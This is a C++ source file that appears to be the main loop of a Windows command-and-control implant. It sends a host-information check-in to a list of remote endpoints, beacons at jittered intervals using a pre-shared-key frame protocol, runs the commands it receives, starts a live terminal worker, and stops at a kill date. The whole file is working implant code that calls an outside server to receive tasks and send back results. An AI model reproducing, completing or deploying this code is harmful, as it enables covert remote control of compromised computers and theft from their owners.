#include <windows.h>

#include <nlohmann/json.hpp>

#include <algorithm>
#include <chrono>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <iostream>
#include <random>
#include <string>
#include <thread>
#include <vector>

#include "commands.hpp"
#include "config.hpp"
#include "crypto.hpp"
#include "frame.hpp"
#include "sysinfo.hpp"
#include "terminal.hpp"
#include "transport.hpp"
#include "winutil.hpp"

namespace {

using nlohmann::json;

constexpr size_t kMaxPendingBytes = 4u * 1024u * 1024u;
constexpr size_t kMaxPendingResults = 64;

bool debug_enabled() {
  const std::string v = rc::get_env_utf8("RC_AGENT_DEBUG");
  return v == "1" || v == "true";
}

void logline(const std::string& msg) {
  if (!debug_enabled()) return;
  std::cout << "[agent] " << msg << std::endl;
}

int64_t now_ms() {
  using namespace std::chrono;
  return duration_cast<milliseconds>(system_clock::now().time_since_epoch()).count();
}

void sleep_jitter(int sleep_s, int jitter) {
  sleep_s = std::max(1, sleep_s);
  jitter = std::clamp(jitter, 0, 90);
  static thread_local std::mt19937 rng(std::random_device{}());
  std::uniform_int_distribution<int> pct(-jitter, jitter);
  const long long ms = static_cast<long long>(sleep_s) * 1000;
  const long long actual = ms + ms * pct(rng) / 100;
  std::this_thread::sleep_for(std::chrono::milliseconds(std::max(500LL, actual)));
}

bool sid_from_hex(const std::string& hex, rc::Sid& out) {
  if (hex.size() != out.size() * 2) return false;
  const auto raw = rc::hex_decode(hex);
  if (raw.size() != out.size()) return false;
  std::copy(raw.begin(), raw.end(), out.begin());
  return true;
}

// Keeps the result backlog under the frame budget by dropping the oldest
// entries first; a task whose result is dropped stays 'sent' server-side.
void trim_pending(json& pending) {
  while (!pending.empty() && (pending.size() > kMaxPendingResults ||
                              pending.dump().size() > kMaxPendingBytes)) {
    pending.erase(pending.begin());
  }
}

json run_task(const json& task, rc::AgentState& st) {
  const std::string id = task.value("id", "");
  const std::string type = task.value("type", "");
  const json args = task.value("args", json::object());

  json out = {{"id", id}, {"ok", true}, {"output", ""}, {"error", ""}, {"b64", false}};
  if (id.empty() || type.empty()) {
    out["ok"] = false;
    out["error"] = "malformed task";
    return out;
  }

  logline("task " + id + " type=" + type);
  const rc::CommandResult r = rc::run_command(type, args, st);
  out["ok"] = r.ok;
  out["output"] = r.output;
  out["error"] = r.error;
  out["b64"] = r.b64;
  return out;
}

}  // namespace

int main(int argc, char** argv) {
  using namespace rc;

  Sid resume_sid{};
  bool have_resume = false;
  for (int i = 1; i < argc; ++i) {
    const std::string a = argv[i];
    if (a == "--resume" && i + 1 < argc) {
      resume_sid = {};
      have_resume = sid_from_hex(argv[++i], resume_sid);
    }
  }

  AgentConfig cfg;
  std::string err;
  if (!load_agent_config(cfg, err)) {
    logline("config load failed: " + err);
    return 1;
  }
  if (!net_init(err)) {
    logline("network init failed: " + err);
    return 1;
  }

  const auto key = cfg.psk();
  if (key.size() != 32) {
    logline("psk is not 32 bytes");
    net_cleanup();
    return 1;
  }

  AgentState st;
  st.sleep_s = cfg.sleep_s;
  st.jitter = cfg.jitter;
  st.kill_date = cfg.kill_date;

  // `--resume <sid>` is how reconnect restarts a running agent: the spawned
  // copy HELLOs with the session id it must keep.
  const std::string resume_hex =
      have_resume ? hex_encode(std::vector<uint8_t>(resume_sid.begin(), resume_sid.end())) : "";

  logline("v" + cfg.ver + " tag=" + cfg.tag + " endpoints=" +
          std::to_string(cfg.endpoints.size()));

  Sid sid{};
  // HELLO carries the 8-byte payload tag in the first half of the sid field so
  // the core can pick the PSK before the session id exists.
  Sid hello_sid{};
  if (const auto tag_bytes = hex_decode(cfg.tag); tag_bytes.size() == 8) {
    std::memcpy(hello_sid.data(), tag_bytes.data(), 8);
  } else {
    logline("tag is not 8 bytes");
    net_cleanup();
    return 1;
  }
  bool have_sid = false;
  json pending = json::array();
  size_t preferred = 0;

  // A BEACON body is the same shape for a regular check-in and the final flush
  // that carries an exit result, so both build it through one place.
  auto beacon_request = [&](std::string& out) {
    trim_pending(pending);
    const json body = {{"results", pending},
                       {"meta", {{"sleep", st.sleep_s}, {"jitter", st.jitter}}}};
    return frame_build(key, FrameType::Beacon, sid,
                       body.dump(-1, ' ', false, json::error_handler_t::replace), out);
  };

  for (;;) {
    if (st.kill_date > 0 && now_ms() > st.kill_date) {
      logline("kill date reached");
      break;
    }

    bool reached = false;
    bool worked = false;
    for (size_t attempt = 0; attempt < cfg.endpoints.size() && !reached; ++attempt) {
      const size_t idx = (preferred + attempt) % cfg.endpoints.size();
      const Endpoint& ep = cfg.endpoints[idx];

      auto transport = make_transport(ep.kind);
      if (!transport->connect(ep, cfg.tls_verify, err)) {
        logline(ep.kind + " " + ep.host + ":" + std::to_string(ep.port) + " connect: " + err);
        transport->close();
        continue;
      }

      std::string request;
      bool built = false;
      if (!have_sid) {
        json hello = sysinfo_json();
        if (have_resume) hello["resume_sid"] = resume_hex;
        built = frame_build(key, FrameType::Hello, hello_sid,
                            hello.dump(-1, ' ', false, json::error_handler_t::replace),
                            request);
      } else {
        built = beacon_request(request);
      }
      if (!built) {
        logline("frame build failed");
        transport->close();
        break;
      }

      std::string reply;
      if (!transport->exchange(request, reply, err)) {
        logline(ep.kind + " exchange: " + err);
        transport->close();
        continue;
      }
      transport->close();

      Frame frame;
      if (!frame_open(key, reply, frame)) {
        logline("reply frame rejected");
        continue;
      }

      preferred = idx;
      reached = true;

      if (frame.type == FrameType::HelloAck) {
        json ack;
        try {
          ack = json::parse(frame.payload);
        } catch (...) {
          logline("hello_ack json invalid");
          continue;
        }
        if (!sid_from_hex(ack.value("sid", ""), sid)) {
          logline("hello_ack carried no sid");
          continue;
        }
        have_sid = true;
        st.sid_hex = ack.value("sid", std::string());
        st.sleep_s = std::clamp(ack.value("sleep", st.sleep_s), 1, 3600);
        st.jitter = std::clamp(ack.value("jitter", st.jitter), 0, 90);
        logline("checked in sid=" + ack.value("sid", std::string()));
        start_terminal_worker(cfg, sid);
        break;
      }

      if (frame.type != FrameType::Task) {
        logline("unexpected frame type");
        continue;
      }

      json body;
      try {
        body = json::parse(frame.payload);
      } catch (...) {
        logline("task frame json invalid");
        continue;
      }

      if (body.contains("config") && body["config"].is_object()) {
        const auto& c = body["config"];
        if (c.contains("sleep") && c["sleep"].is_number_integer()) {
          st.sleep_s = std::clamp(c["sleep"].get<int>(), 1, 3600);
        }
        if (c.contains("jitter") && c["jitter"].is_number_integer()) {
          st.jitter = std::clamp(c["jitter"].get<int>(), 0, 90);
        }
      }

      if (body.contains("tasks") && body["tasks"].is_array()) {
        for (const auto& task : body["tasks"]) {
          if (!task.is_object()) continue;
          pending.push_back(run_task(task, st));
          worked = true;
        }
      }

      if (st.exit_requested) break;
    }

    if (st.exit_requested) break;

    if (!reached) {
      // No endpoint answered; back off without burning the beacon cadence.
      sleep_jitter(std::min(60, std::max(10, st.sleep_s * 3)), 20);
      continue;
    }
    if (worked) {
      // Results are in hand. One short round trip flushes them instead of
      // waiting out the whole sleep interval, which is what makes a queued
      // command feel like a live shell rather than a scheduled job.
      std::this_thread::sleep_for(std::chrono::milliseconds(150));
      continue;
    }
    sleep_jitter(st.sleep_s, st.jitter);
  }

  // The loop can stop (exit, kill date) with results still in hand. One last
  // beacon flushes them so the server closes those tasks instead of expiring
  // them three intervals later.
  if (have_sid && !pending.empty()) {
    for (const auto& ep : cfg.endpoints) {
      auto transport = make_transport(ep.kind);
      if (!transport->connect(ep, cfg.tls_verify, err)) {
        transport->close();
        continue;
      }
      std::string request;
      std::string reply;
      const bool sent = beacon_request(request) && transport->exchange(request, reply, err);
      transport->close();
      if (sent) break;
    }
  }

  net_cleanup();
  return 0;
}
